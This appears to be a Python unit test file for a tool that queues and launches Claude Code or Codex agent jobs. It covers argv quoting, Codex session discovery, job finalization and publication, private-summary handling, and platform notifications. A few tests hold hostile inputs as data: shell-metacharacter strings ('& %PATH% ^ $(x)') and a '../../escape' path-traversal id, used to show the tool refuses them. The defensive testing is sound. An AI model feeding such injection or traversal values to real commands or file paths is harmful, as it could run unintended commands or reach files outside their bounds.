        self.assertEqual(yakala._agent_windows_argv(command), command)
        self.assertRaises(ValueError, yakala._agent_windows_argv, ['cli', command[1] + 'x'])

    def test_valid_request_can_exceed_createprocess_limit_after_json_and_quoting(self):
        result, saved_job, card = self.windowed(request='"' * yakala.AGENT_MAX_REQUEST)
        for character in ('"', '\\', '\U0001F680', '\x01'):
            with self.subTest(character=repr(character)):
                job = dict(saved_job, request=character * yakala.AGENT_MAX_REQUEST)
                with patch.object(yakala, '_agent_window_supported', return_value=True), \
                        patch.object(yakala, '_agent_executable', return_value=['C:/Claude/claude.exe']), \
                        self.assertRaisesRegex(ValueError, 'gizli'):
                    yakala._agent_command(self.vault, self.state, job, job['config'])
                self.assertTrue(card['path'].is_file())

    @unittest.skipUnless(os.name == 'nt', 'requires real Windows CreateProcessW')
    def test_real_windows_argv_round_trip_has_no_shell_expansion(self):
        values = ['--dangerously-skip-permissions', '" & %PATH% ^ ! <> $(x)',
                  '\U0001F680 Örnek', 'tail \\\\', 'quote \\\" end', 'line\nnext']
        command = [sys.executable, '-c', 'import json,sys; print(json.dumps(sys.argv[1:], ensure_ascii=True))', *values]
        result = subprocess.run(yakala._agent_windows_argv(command), capture_output=True,
                                text=True, check=True, timeout=15, shell=False, env=inherited_env())
        self.assertEqual(json.loads(result.stdout), values)

    def run_window(self, poll, manifest, client='claude', session=None, session_error=None):
        result, job, card = self.windowed(client=client)
        folder = self.job_dir(job)
        if manifest:
            (folder / 'result.json').write_text('{}', encoding='utf-8')
        process = types.SimpleNamespace(pid=777, poll=Mock(return_value=poll), kill=Mock())
        with self.window_process_identity(process.pid), \
                patch.object(yakala, '_agent_window_supported', return_value=True), \
                patch.object(yakala.subprocess, 'Popen', return_value=process) as popen, \
                patch.object(yakala, '_agent_finalize', return_value=('completed', 'tamam')) as finalize, \
                patch.object(yakala, '_agent_codex_window_session', return_value=session, side_effect=session_error) as discover, \
                patch('time.sleep'):
            outcome = yakala._agent_run_window(self.vault, self.state, job, [client + '.exe', 'istem'])
        if client == 'claude' or not manifest:
            discover.assert_not_called()
        return outcome, process, popen, finalize, job

    def test_codex_window_cannot_finalize_without_an_unambiguous_session(self):
        for error in (None, ValueError('birden fazla yeni oturum'), OSError('meta okunamadi')):
            with self.subTest(error=error):
                outcome, process, popen, finalize, job = self.run_window(None, True, client='codex', session_error=error)
                self.assertEqual(outcome[0], 'approval_required')
                self.assertIn('oturum', outcome[1])
                finalize.assert_not_called()
                process.kill.assert_not_called()
                self.assertIsNone(job['session_id'])
                yakala._agent_end(self.vault, self.state, job, *outcome)

    def test_closing_the_window_without_a_result_is_not_completion(self):
        outcome, process, popen, finalize, job = self.run_window(poll=0, manifest=False)
        self.assertEqual(outcome[0], 'approval_required')
        finalize.assert_not_called()

class AgentCodexWindowSessionTest(AgentFiles):
    def setUp(self):
        super().setUp()
        self.codex_home.side_effect = CODEX_HOME  # the real lookup; only the environment below is a fixture
        self.codex_home = Path(self.tmp.name) / 'Codex Home'
        self.sessions = self.codex_home / 'sessions' / '2026' / '10' / '18'
        self.sessions.mkdir(parents=True)
        self.started_ns = int(yakala.datetime.fromisoformat('2026-10-18T09:00:00+00:00').timestamp()) * 1000000000
        self.enterContext(patch.dict(yakala.os.environ, CODEX_HOME=str(self.codex_home)))
        self.enterContext(patch('time.time_ns', return_value=self.started_ns + 10000000000))

    def rollout(self):
        session = str(uuid.uuid4())
        path = self.sessions / f'rollout-2026-10-18T12-00-01-{session}.jsonl'
        meta = {'id': session, 'timestamp': '2026-10-18T09:00:01.000Z', 'cwd': str(self.vault)}
        path.write_bytes(json.dumps({'type': 'session_meta', 'payload': meta}).encode('utf-8') +
                         b'\n' + b'\xff' * 100000)  # The transcript must never be decoded.
        os.utime(path, ns=(self.started_ns + 2000000000, self.started_ns + 2000000000))
        return session, path

    def test_first_millisecond_belongs_only_to_the_matching_vault(self):
        session, _ = self.rollout()
        start = self.started_ns + 1_000_999_999
        self.assertEqual(yakala._agent_codex_window_session(self.vault, start), session)
        self.assertIsNone(yakala._agent_codex_window_session(self.vault.parent, start))

    def test_two_new_sessions_in_the_vault_are_ambiguous(self):
        self.rollout()
        self.rollout()
        self.assertRaises(ValueError, yakala._agent_codex_window_session, self.vault, self.started_ns)

    def test_window_finds_fixture_session_after_launch_before_finalizing(self):
        self.configure('codex', gorunum='pencere')
        result, job, card = self.queued()
        folder = self.job_dir(job)
        observed = []
        process = Mock(pid=777)
        def launch(*args, **kwargs):
            session, path = self.rollout()
            observed.append(session)
            (folder / 'result.json').write_text('{}', encoding='utf-8')
            return process
        with self.window_process_identity(process.pid), \
                patch.object(yakala.subprocess, 'Popen', side_effect=launch), \
                patch('time.time_ns', side_effect=[self.started_ns, self.started_ns + 10000000000]), \
                patch.object(yakala, '_agent_finalize', return_value=('completed', 'tamam')) as finalize:
            self.assertEqual(yakala._agent_run_window(self.vault, self.state, job, ['codex.exe']),
                             ('completed', 'tamam'))
        self.assertEqual(finalize.call_args.args[2]['session_id'], observed[0])
        self.assertEqual(yakala._agent_load_job(self.vault, self.state, job['id'])['session_id'], observed[0])

class AgentPreflightTest(AgentFiles):
    def test_only_a_supported_claude_version_is_accepted_without_a_model_call(self):
        for output, supported in (('2.1.296 (Claude Code)', True), ('2.1.258 (Claude Code)', False),
                                  ('unexpected version output', False)):
            with self.subTest(output=output), simulated('posix', sys.platform), \
                    patch.object(yakala, '_run_to_files', return_value=(0, output.encode('utf-8'), b'')) as run:
                if supported:
                    self.assertEqual(yakala._agent_preflight('claude', ['claude'], self.vault), ())
                else:
                    self.assertRaises(ValueError, yakala._agent_preflight, 'claude', ['claude'], self.vault)
                run.assert_called_once()
                command, _timeout, cwd = run.call_args.args[:3]
                self.assertEqual((command, cwd), (['claude', '--version'], str(self.vault)))

class AgentEventsTest(AgentFiles):
    def events(self, client, rows):
        path = Path(self.tmp.name) / 'agent.log'
        path.write_text('\n'.join(row if isinstance(row, str) else json.dumps(row, ensure_ascii=False)
                                  for row in rows) + '\n', encoding='utf-8')
        return yakala._agent_events(path, client)

    def test_final_event_decides_the_outcome_of_a_run(self):
        session = str(uuid.uuid4())
        result = {'type': 'result', 'subtype': 'success', 'is_error': False, 'session_id': session, 'result': 'Bitti.'}
        started = {'type': 'thread.started', 'thread_id': session}
        for name, client, rows, expected in (
                ('claude success', 'claude', [result], {'ok': True, 'denied': False}),
                # Real Claude Code 2.1.x: a usage limit ends with subtype 'success', is_error true.
                ('claude usage limit', 'claude', [dict(result, is_error=True, result="You've hit your session limit")],
                 {'ok': False, 'error': "You've hit your session limit"}),
                ('claude failure', 'claude', [{'type': 'result', 'subtype': 'error_during_execution', 'is_error': True,
                                               'session_id': session, 'errors': ['limit exceeded']}],
                 {'ok': False, 'error': 'error_during_execution'}),
                ('claude denied tool', 'claude', [dict(result, permission_denials=[{'tool_name': 'Bash', 'tool_input': {}}])],
                 {'denied': True}),
                ('codex success', 'codex', ['worker header', started, {'type': 'turn.started'},
                                            {'type': 'item.completed', 'item': {'type': 'agent_message', 'text': 'Tamam.'}},
                                            {'type': 'turn.completed', 'usage': {'input_tokens': 3, 'output_tokens': 2}}],
                 {'ok': True}),
                ('codex failure', 'codex', [started, {'type': 'turn.failed', 'error': {'message': 'Rate limit exceeded'}}],
                 {'ok': False, 'error': "{'message': 'Rate limit exceeded'}"})):
            with self.subTest(name):
                observed = self.events(client, rows)
                self.assertEqual({key: observed[key] for key in expected}, expected)
                self.assertEqual(observed['session_id'], session)

    def test_unicode_line_separators_do_not_hide_the_result(self):
        # JSON may carry these characters raw; only \n ends a JSONL record.
        session = str(uuid.uuid4())
        for separator in ('\u2028', '\u2029', '\x85'):
            text = 'İlk satır.' + separator + 'Son satır.'
            streams = {'claude': [{'type': 'result', 'subtype': 'success', 'is_error': False,
                                   'session_id': session, 'result': text}],
                       'codex': [{'type': 'thread.started', 'thread_id': session},
                                 {'type': 'turn.completed', 'note': text}]}
            for client, rows in streams.items():
                with self.subTest(client=client, separator=hex(ord(separator))):
                    result = self.events(client, rows)
                    self.assertEqual((result['ok'], result['session_id']), (True, session))

class AgentRecoveryTest(AgentFiles):
    def test_failed_wakeup_does_not_overwrite_a_job_claimed_by_another_worker(self):
        self.configure()
        saved, original = self.card()
        def claimed_before_failure(vault, state):
            current = yakala.find_card(vault, saved['id'], state)
            job = yakala._agent_load_job(vault, state, current['meta']['ajan_isi'])
            self.save_job(job, state='running', agent_pid=4321)
            yakala._agent_update_card(vault, job, 'ajanda', ajan_asama='calisiyor')
            raise OSError('Only the redundant wake-up process failed')
        self.spawned.side_effect = claimed_before_failure
        result = yakala.enqueue_agent(self.vault, self.state, saved['id'], 'Kaynağı işle.')
        job = yakala._agent_load_job(self.vault, self.state, result['job_id'])
        card = yakala.find_card(self.vault, saved['id'], self.state)
        self.assertEqual((job['state'], job['agent_pid']), ('running', 4321))
        self.assertEqual((card['meta']['durum'], card['meta']['ajan_asama']), ('ajanda', 'calisiyor'))

    def test_precommit_crash_preserves_the_card_and_does_not_block_the_next_job(self):
        self.configure()
        first, interrupted, original = self.queued(text='Interrupted preparation')
        self.save_job(interrupted, state='preparing')
        yakala.write_card(original['path'], original['meta'], original['body'])
        before = original['path'].read_bytes()
        second, next_job, next_card = self.queued(text='The next independent request')

        self.assertEqual((self.run_worker(), original['path'].read_bytes()), ([next_job['id']], before))
        self.assertEqual(yakala._agent_load_job(self.vault, self.state, interrupted['id'])['state'], 'approval_required')
        self.assertEqual(yakala._agent_load_job(self.vault, self.state, next_job['id'])['state'], 'approval_required')

class AgentFinalizationTest(AgentFiles):
    TRACK = b'ID3\x04\0\0\0\0\0\0a deterministic public test track'

    def assertNewestEntry(self, fixture):
        self.assertEqual(fixture.last.read_bytes(), fixture.last_before)
        saved = yakala._agent_load_job(self.vault, self.state, fixture.job['id'])
        journal = self.vault / saved['journal']
        self.assertEqual(journal.parent, fixture.card['path'].parent / 'Ajan')
        self.assertRegex(journal.name, r'^Gunluk-\d{4}-\d\d\.md$')
        text = yakala._agent_read_note(journal)
        self.assertIn('visibility: "internal"', text)
        self.assertRegex(text, r'(?m)^- \d{4}-\d\d-\d\d \d\d:\d\d · claude · ' +
                         fixture.job['session_id'][:8] + r' · (completed|approval_required)\n')
        import re
        from urllib.parse import unquote
        targets = [(journal.parent / unquote(link)).resolve() for link in re.findall(r'\[[^\]]+\]\(([^)]+)\)', text)]
        self.assertEqual(targets, [fixture.card['path'], self.vault / saved['outcome'], self.vault / saved['receipt']])
        self.assertNotIn(fixture.job['session_id'], text)  # Only the first eight characters.
        return text

    def prepared(self, download_names=('track.mp3',)):
        (self.vault / 'beyin.py').write_text('# Test receipt entry; never executed.\n', encoding='utf-8')
        memory = self.vault / 'memory'
        memory.mkdir()
        last = memory / 'Last-Session.md'
        last.write_text('# Last Session\n\nAnother session wrote this.\n', encoding='utf-8')
        other = memory / 'existing.md'
        other.write_text('Existing knowledge must not be replaced.\n', encoding='utf-8')
        self.configure(last_session_path='memory/Last-Session.md')
        result, job, card = self.queued(request='Bu parçayı indir ve kaynağını hatırla.',
                                         url='https://example.com/music', why='Kullanıcının kaynak notu.')
        self.start_tools(job)
        note = self.tool(job, 'write_note', title='Verified music', content='Public track: https://example.com/track.mp3')
        downloads = []
        source = {'url': job['url'], 'text': 'Available tracks',
                  'links': ['https://example.com/' + name for name in download_names]}
        with patch.object(yakala, '_agent_fetch_source', return_value=source):
            self.tool(job, 'fetch_source', url=job['url'])
        with audio_transfer(self.TRACK):
            for filename in download_names:
                downloads.append(self.tool(job, 'download', url='https://example.com/' + filename, filename=filename))
        self.tool(job, 'complete', status='completed', summary='Kaynak doğrulandı ve dosya hazırlandı.',
                  notes=[note['path']], downloads=downloads)
        return types.SimpleNamespace(job=job, card=card, card_before=card['path'].read_bytes(),
                                     last=last, last_before=last.read_bytes(), other=other, other_before=other.read_bytes(),
                                     note=note, note_before=(self.vault / note['path']).read_bytes(), downloads=downloads,
                                     target=self.downloads / ('track-yakala-' + job['id'][:8] + '.mp3'))

    def receipt_process(self, fixture, source='valid', status='succeeded'):
        """Model the probed integration contract; no beyin.py implementation is assumed or executed."""
        def run(argv, timeout, cwd=None):
            self.assertEqual(argv[1:3], [str(self.vault / 'beyin.py'), 'receipt'])
            self.assertEqual(cwd, str(self.vault))
            if '--help' in argv:
                return 0, '--file --harness --session --json', ''
            self.assertEqual(argv[argv.index('--harness') + 1], fixture.job['client'])
            self.assertNotIn('--session', argv)  # beyin.py: --file cannot be combined with receipt flags
            payload = json.loads(Path(argv[argv.index('--file') + 1]).read_text(encoding='utf-8'))
            self.assertEqual(payload['session'], fixture.job['session_id'])
            self.assertEqual(payload['event_id'], 'yakala-' + fixture.job['id'])
            self.assertIn(fixture.job['card_path'], payload['refs'])
            self.assertIn(fixture.note['path'], payload['refs'])
            reference = 'memory/receipt-' + fixture.job['id'] + '.md'
            if source != 'missing':
                text = payload['event_id'] if source == 'valid' else 'This source does not confirm that receipt.'
                with (self.vault / reference).open('x', encoding='utf-8') as output:
                    output.write('# Receipt\n\n' + text + '\n')
            response = {'event_id': payload['event_id'], 'source': reference}
            if status is not None:
                response['status'] = status
            return 0, json.dumps(response), ''
        return patch.object(yakala, '_run', side_effect=run)

    def successful_cli(self, fixture, observed=True):
        owned = owned_cli()

        def launch(command, **options):
            self.assertNotIn(fixture.job['request'], command)
            self.assertIn(fixture.job['request'], options['stdin'].read().decode('utf-8'))
            event = {'type': 'result', 'subtype': 'success', 'is_error': False,
                     'session_id': fixture.job['session_id'], 'result': 'Finished'}
            if not observed:
                del event['session_id']
            options['stdout'].write(json.dumps(event).encode('utf-8') + b'\n')
            return owned
        return owned, launch

    def test_success_publishes_exact_bytes_and_verified_memory(self):
        self.check_publication(conflict=False)

    def test_conflicting_destination_keeps_user_bytes_and_requires_approval(self):
        self.check_publication(conflict=True)

    def check_publication(self, conflict):
        f = self.prepared(('track.mp3', 'existing.mp3') if conflict else ('track.mp3',))
        other = self.downloads / ('existing-yakala-' + f.job['id'][:8] + '.mp3')
        if conflict:
            other.write_bytes(b'User file')
        # Exercise both a successful download and a name collision without hard links.
        fallback = patch.object(os, 'link', side_effect=OSError(errno.ENOTSUP, 'no hard links'))
        with self.receipt_process(f), (fallback if conflict else contextlib.nullcontext()):
            terminal, summary = yakala._agent_finalize(self.vault, self.state, f.job)
        self.assertEqual(terminal, 'approval_required' if conflict else 'completed')
        self.assertEqual((f.card['path'].read_bytes(), f.other.read_bytes()), (f.card_before, f.other_before))
        self.assertEqual((self.vault / f.note['path']).read_bytes(), f.note_before)
        self.assertEqual(f.target.read_bytes(), self.TRACK)
        saved = yakala._agent_load_job(self.vault, self.state, f.job['id'])
        self.assertEqual(saved['publication_intents'][0]['state'], 'published')
        item, = saved['published']
        self.assertEqual(item['sha256'], hashlib.sha256(self.TRACK).hexdigest())
        self.assertEqual((item['path'], item['source_url']), (str(f.target), 'https://example.com/track.mp3'))
        self.assertIn('yakala-' + f.job['id'], (self.vault / saved['receipt']).read_text(encoding='utf-8'))
        entry = self.assertNewestEntry(f)
        self.assertEqual(entry.count('<!-- yakala-ajan:' + f.job['id'] + ' -->'), 1)
        self.assertNotIn(summary, entry)
        outcome = (self.vault / saved['outcome']).read_text(encoding='utf-8')
        if conflict:
            part = other.with_name(other.name + '.part')
            self.assertEqual((other.read_bytes(), part.read_bytes()), (b'User file', self.TRACK))
            self.assertEqual(saved['publication_intents'][1]['partial'], str(part))
            self.assertIn(json.dumps(str(part), ensure_ascii=False), outcome)
            self.assertIn('approval_required', entry)
            payload = json.loads((self.job_dir(f.job) / 'receipt.json').read_text(encoding='utf-8'))
            self.assertIn('approval_required', payload['summary'])
            self.assertIn(saved['outcome'], payload['refs'])
        yakala._agent_end(self.vault, self.state, f.job, terminal, summary)
        card = yakala.find_card(self.vault, f.card['id'], self.state)
        self.assertEqual(card['meta']['durum'], 'onay-bekliyor' if conflict else 'islendi')
        self.assertEqual(card['body'], f.card['body'])

    def assertSummaryOmitted(self, visibility):
        fixture = self.prepared(download_names=())
        meta = dict(fixture.card['meta'], visibility=visibility)
        fixture.card['path'].write_text(yakala._dump(meta, fixture.card['body']), encoding='utf-8')
        folder = self.job_dir(fixture.job)
        manifest = json.loads((folder / 'result.json').read_text(encoding='utf-8'))
        manifest['summary'] = 'PRIVATE_SUMMARY_CANARY: ad, adres ve ozel sonuc.'
        yakala._agent_json(folder / 'result.json', manifest)
        with self.receipt_process(fixture):
            yakala._agent_finalize(self.vault, self.state, fixture.job)
        journal = self.assertNewestEntry(fixture)
        self.assertNotIn('PRIVATE_SUMMARY_CANARY', journal)
        self.assertNotIn(fixture.job['request'], journal)
        self.assertNotIn(fixture.job['url'], journal)
        outcome = self.vault / fixture.job['outcome']
        self.assertIn('PRIVATE_SUMMARY_CANARY', yakala._agent_read_note(outcome, own=True))
        self.assertRaisesRegex(ValueError, 'private', yakala._agent_read_note, outcome)

    def test_private_card_summary_stays_in_private_result_and_out_of_journal(self):
        self.assertSummaryOmitted('private')

    def test_internal_card_can_also_have_a_private_summary(self):
        self.assertSummaryOmitted('internal')

    def test_change_seen_before_replace_keeps_the_other_writer_and_adds_no_entry(self):
        # Accepted residual risk (documented): a write landing after this check and before
        # os.replace is lost; there is no portable compare-and-swap for tools without our lock.
        fixture = self.prepared(download_names=())
        journal = fixture.card['path'].parent / 'Ajan' / ('Gunluk-' + yakala.now().strftime('%Y-%m') + '.md')
        journal.write_bytes(b'# Agent journal\r\n\r\nAn earlier entry.\r\n')
        concurrent = journal.read_bytes() + b'Concurrent editor: important new decision.\r\n'
        original = yakala._agent_insert_journal
        def insert(before, card):
            journal.write_bytes(concurrent)
            return original(before, card)
        with self.receipt_process(fixture), patch.object(yakala, '_agent_insert_journal', side_effect=insert), \
                self.assertRaises(ValueError):
            yakala._agent_finalize(self.vault, self.state, fixture.job)
        self.assertEqual((journal.read_bytes(), fixture.last.read_bytes()), (concurrent, fixture.last_before))
        saved = yakala._agent_load_job(self.vault, self.state, fixture.job['id'])
        self.assertTrue((self.vault / saved['outcome']).is_file())
        self.assertTrue((self.vault / saved['receipt']).is_file())
        self.assertNotIn('journal', saved)

    def test_unknown_receipt_status_is_not_verified(self):
        fixture = self.prepared()
        with self.receipt_process(fixture, status='queued'), self.assertRaises(ValueError):
            yakala._agent_finalize(self.vault, self.state, fixture.job)
        self.assertEqual(fixture.last.read_bytes(), fixture.last_before)

    def run_incomplete(self, observed):
        f = self.prepared()
        owned, launch = self.successful_cli(f, observed)
        with patch.object(yakala, '_agent_executable', return_value=['fake-claude']), \
                patch.object(yakala, '_agent_preflight'), patch.object(yakala, '_agent_owned_process', side_effect=launch), \
                self.window_process_identity(owned.process.pid), patch.object(yakala, '_agent_notify') as notify, \
                self.receipt_process(f, source='missing'):
            yakala._agent_run_job(self.vault, self.state, f.job)
        owned.close.assert_called_once_with()
        saved = yakala._agent_load_job(self.vault, self.state, f.job['id'])
        card = yakala.find_card(self.vault, f.card['id'], self.state)
        self.assertEqual((card['body'], f.last.read_bytes()), (f.card['body'], f.last_before))
        self.assertEqual(f.other.read_bytes(), f.other_before)
        self.assertEqual((self.vault / f.note['path']).read_bytes(), f.note_before)
        self.assertFalse(saved.get('receipt'))
        self.assertNotIn('completed', [c.args[2] for c in notify.call_args_list])
        self.assertEqual((bool(saved.get('outcome')), f.target.exists()), (observed, observed))
        if observed:
            self.assertEqual(f.target.read_bytes(), self.TRACK)
        return saved['state'], card['meta']['durum']

    def test_missing_receipt_preserves_output_for_review(self):
        self.assertEqual(self.run_incomplete(True), ('approval_required', 'onay-bekliyor'))

    def test_exit_zero_without_observed_session_never_publishes(self):
        self.assertEqual(self.run_incomplete(False), ('failed', 'hata'))

    def test_timeout_closes_the_owned_process_tree_before_recording_terminal_status(self):
        self.configure(timeout_seconds=30)
        result, job, card = self.queued()
        observed = []
        owned = owned_cli(None, side_effect=lambda: observed.append('tree-closed'))
        original_end = yakala._agent_end
        def record_end(*args):
            observed.append('terminal-recorded')
            return original_end(*args)

        # Model the Windows job's close boundary, without loading Win32 or signalling a real PID.
        worker_identity = yakala._agent_process_identity(os.getpid())
        with simulated('nt', 'unit-test'), \
                patch.object(yakala, '_agent_executable', return_value=['fake-claude']), \
                patch.object(yakala, '_agent_process_identity', return_value=worker_identity), \
                patch.object(yakala, '_agent_preflight'), patch.object(yakala, '_agent_owned_process', return_value=owned), \
                patch('time.monotonic', side_effect=[0, 31]), patch.object(yakala, '_agent_end', side_effect=record_end):
            yakala._agent_run_job(self.vault, self.state, job)
        self.assertEqual(observed, ['tree-closed', 'terminal-recorded'])
        owned.close.assert_called_once()
        owned.process.wait.assert_not_called()
        saved = yakala._agent_load_job(self.vault, self.state, job['id'])
        self.assertEqual(saved['state'], 'failed')
        self.assertIn('TimeoutError', saved['result_summary'])
        self.assertEqual(yakala.find_card(self.vault, card['id'], self.state)['meta']['durum'], 'hata')

class _PopupRoot(pano.Root):
    def __init__(self, script):
        super().__init__(script)
        self.key_results = {}

    def bind(self, sequence, handler, add=None):
        def record(event):
            self.key_results[sequence] = handler(event)
            return self.key_results[sequence]
        super().bind(sequence, record, add)

class AgentPopupTest(AgentFiles):
    def popup(self, script, context=None):
        root = _PopupRoot(script)
        widgets = dict(Tk=lambda: root, Canvas=pano.Canvas, Entry=pano.Entry, Label=pano.Label, StringVar=pano.StringVar)
        enqueue = yakala.enqueue_agent
        def host_enqueue(*args, **kwargs):
            # Queue files use the host lock and fsync even when the popup simulates Linux on Windows.
            with patch.object(yakala, 'os', os), patch.object(sys, 'platform', HOST):
                return enqueue(*args, **kwargs)
        with window_model(widgets, platform='linux'), patch.object(yakala, 'enqueue_agent', host_enqueue), \
                patch.dict(os.environ, {'BEYIN_YAKALA_SNAPSHOT': ''}), patch.object(yakala, '_window_chrome'):
            return yakala.popup(self.vault, context or {}, state=self.state), root

    def test_ctrl_enter_preserves_a_request_without_any_selected_source(self):
        self.configure()
        request = 'Yarınki planım için yeni bir not oluştur.'
        result, root = self.popup([('type', request), ('key', '<Control-Return>')])
        card = yakala.find_card(self.vault, result['id'], self.state)
        job = yakala._agent_load_job(self.vault, self.state, card['meta']['ajan_isi'])
        self.assertEqual(job['request'], request)
        self.assertIn(request, card['body'])
        self.assertEqual((card['meta']['durum'], root.key_results['<Control-Return>']), ('ajanda', 'break'))
        self.spawned.assert_called_once()

    def test_ctrl_enter_on_a_recaptured_finished_card_drops_the_reprocess_hint(self):
        self.configure()
        url = 'https://ornek.com/bitmis-yazi'
        first = yakala.capture(self.vault, url=url, why='ilk neden', state=self.state)
        yakala.finish(self.vault, first['id'], state=self.state)
        result, _root = self.popup([('type', 'Bunu yeniden incele.'), ('key', '<Control-Return>')], {'url': url})
        self.assertEqual((result['status'], result['id']), ('mevcut_karta_eklendi', first['id']))
        self.assertEqual(yakala.find_card(self.vault, first['id'], self.state)['meta']['durum'], 'ajanda')
        self.assertNotIn('ipucu', result)
        self.assertNotEqual(result.get('durum'), 'islendi')

    def test_escape_blocks_pending_return_events_during_close_animation(self):
        self.configure()
        for key in ('<Return>', '<Control-Return>'):
            with self.subTest(key=key):
                # Tk can deliver another already-queued key before the next
                # 10 ms fade timer. Escape is cancellation at that point.
                result, root = self.popup([('type', 'İptal edilen istek.'), ('key', '<Escape>'), ('key', key)])
                self.assertEqual((result['status'], yakala.pending(self.vault, self.state)), ('vazgecildi', 0))
                self.assertEqual(root.key_results[key], 'break')
                self.spawned.assert_not_called()

class AgentWorkerLaunchTest(AgentFiles):
    def test_detaches_from_popup_without_a_shell_or_inherited_pipes(self):
        parent = dict(CLAUDECODE='1', CLAUDE_CODE_CHILD_SESSION='1', CLAUDE_CODE_ENTRYPOINT='cli')
        self.enterContext(patch.dict(os.environ, parent))
        self.spawn.stop()
        self.enterContext(patch.multiple(yakala, NO_WINDOW=0x08000000, _windows_python=lambda *a: sys.executable,
                                         _windows_safe_command=lambda argv: argv))
        for name, platform in (('posix', 'linux'), ('nt', 'win32')):
            with simulated(name, platform), patch.object(subprocess, 'Popen') as launch:
                yakala._agent_spawn_worker(self.vault, self.state)
                options = launch.call_args.kwargs
                self.assertFalse(parent.keys() & options['env'].keys())
                self.assertTrue(options['close_fds'])
                self.assertFalse(options.get('shell'))
                self.assertEqual(options['stdin'], subprocess.DEVNULL)
                if name == 'nt':
                    self.assertEqual(options['creationflags'] & 0x09000018, 0x09000000)
                    for key in ('TEMP', 'TMP'):
                        self.assertTrue(Path(options['env'][key]).resolve().is_relative_to(self.state.resolve()))
                    launch.reset_mock()
                    launch.side_effect = OSError('breakaway')
                    self.assertRaises(OSError, yakala._agent_spawn_worker, self.vault, self.state)
                    launch.assert_called_once()
                else:
                    self.assertTrue(options['start_new_session'])
                    self.assertNotIn(subprocess.PIPE, (options['stdout'], options['stderr']))

class AgentPlatformTest(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name).resolve()  # _agent_register_toast passes the resolved vault

    def file(self, relative, text='fixture'):
        path = self.root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding='utf-8')
        return path

    @contextlib.contextmanager
    def notifier(self, platform):
        with mock.patch.object(yakala.sys, 'platform', platform), mock.patch.object(yakala.subprocess, 'run') as run, \
                mock.patch.object(yakala, '_agent_log', create=True) as log:
            yield run, log

    def test_non_executable_client_is_refused_on_posix(self):
        client = self.file('claude')
        with patch.object(sys, 'platform', 'linux'), patch.object(os, 'access', return_value=False):
            self.assertRaises(PermissionError, yakala._agent_executable, 'claude', client)

    def test_npm_shims_run_only_the_package_with_a_trusted_executable(self):
        shim = self.file('npm/claude.cmd', 'THIS MUST NEVER EXECUTE')
        script = self.file('npm/node_modules/@anthropic-ai/claude-code/cli.js')
        node = self.file('Node & Stuff/node.exe')
        with patch.object(sys, 'platform', 'win32'), patch.object(Path, 'read_text', side_effect=AssertionError('shim read')):
            with patch.object(yakala.shutil, 'which', return_value=str(node)):
                self.assertEqual(yakala._agent_executable('claude', str(shim)), [str(node), str(script)])
            native = self.file('npm/node_modules/@anthropic-ai/claude-code/bin/claude.exe')
            with patch.object(yakala.shutil, 'which', side_effect=AssertionError('node lookup')):
                self.assertEqual(yakala._agent_executable('claude', str(shim)), [str(native)])
            codex = self.file('npm/codex.cmd')
            script = self.file('npm/node_modules/@openai/codex/bin/codex.js')
            node = self.file('npm/node.exe')
            self.assertEqual(yakala._agent_executable('codex', codex), [str(node), str(script)])

    def test_unknown_batch_and_missing_package_fail_closed(self):
        bad = self.file('npm/unknown.cmd')
        missing = self.file('npm/claude.cmd')
        with mock.patch.object(yakala.sys, 'platform', 'win32'):
            self.assertRaises(ValueError, yakala._agent_executable, 'claude', bad)
            with mock.patch.object(yakala.shutil, 'which', return_value=None), self.assertRaises(FileNotFoundError):
                yakala._agent_executable('claude', missing)

    def test_linux_notification_ignores_relative_path_and_cwd(self):
        for name in ('notify-send', 'relbin/notify-send', 'trusted/notify-send'):
            tool = self.file(name, '#!/bin/sh\n')
            if os.name != 'nt':
                tool.chmod(0o755)
        local = ['', '.', 'relbin']
        for path, available in ((local, False), (local + [str(tool.parent)], True)):
            with contextlib.chdir(self.root), self.notifier('linux') as (run, _), patch.dict(os.environ, PATH=os.pathsep.join(path)):
                self.assertEqual(yakala._agent_notify(self.root, 'card-123', 'started'), available)
                if available:
                    self.assertEqual(Path(run.call_args.args[0][0]).resolve(), tool)
                else:
                    run.assert_not_called()

    def test_bad_event_or_id_does_not_start_a_command(self):
        with self.notifier(sys.platform) as (run, _):
            self.assertFalse(yakala._agent_notify(self.root, '../../escape', 'started'))
            self.assertFalse(yakala._agent_notify(self.root, 'card-123', 'secret user request'))
            self.assertFalse(yakala._agent_notify(self.root, 'card-123', {'not': 'a string'}))
            run.assert_not_called()

    def test_macos_uses_fixed_script_and_separate_arguments(self):
        with self.notifier('darwin') as (run, _):
            self.assertTrue(yakala._agent_notify(self.root, 'card-123', 'completed'))
            command = run.call_args.args[0]
            self.assertEqual(command[0], '/usr/bin/osascript')
            self.assertIn('on run argv', command[2])
            self.assertNotIn(command[3], command[2])
            self.assertEqual(run.call_args.kwargs['timeout'], 5)

    def windows_notification(self, vault=None, target=None, event='completed'):
        self.file('Windows/System32/WindowsPowerShell/v1.0/powershell.exe')
        with self.notifier('win32') as (run, _), \
                mock.patch.dict(yakala.os.environ, {'SystemRoot': str(self.root / 'Windows')}), \
                mock.patch.object(yakala, '_agent_toast_registered', return_value=True):
            self.assertTrue(yakala._agent_notify(self.root, 'card-123', event, target, vault=vault))
        command, options = run.call_args.args[0], run.call_args.kwargs
        self.assertNotIn('shell', options)
        self.assertNotIn('stdin', options)
        self.assertNotIn(b'card-123', options['input'])
        self.assertEqual((options['creationflags'], options['timeout']), (0x08000000, 5))
        return command, json.loads(options['input'])

    def test_windows_shortcut_sets_app_id_and_releases_interfaces(self):
        ole = Mock()
        ole.CoInitializeEx.return_value = 0
        def create(*args):
            args[-1]._obj.value = 1
            return 0

        ole.CoCreateInstance.side_effect = create
        handles = iter((2, 3))
        released, saved, names = [], [], []
        def call(obj, slot, *args, **_options):
            if slot == 0:
                args[-1]._obj.value = next(handles)
            elif slot == 2:
                released.append(obj.value)
            elif slot == 6 and obj.value == 2:
                names.append(C.wstring_at(args[1]._obj.text))
            elif slot == 6 and obj.value == 3:
                saved.append(args[0])

        with patch.object(C, 'WinDLL', return_value=ole, create=True), patch.object(yakala, '_com_call', call):
            yakala._agent_write_toast_shortcut('test.lnk', 'python.exe', 'args', '.')
        self.assertEqual((names, saved, released), ([yakala.AGENT_TOAST_AUMID], ['test.lnk'], [3, 2, 1]))
        ole.CoUninitialize.assert_called_once()

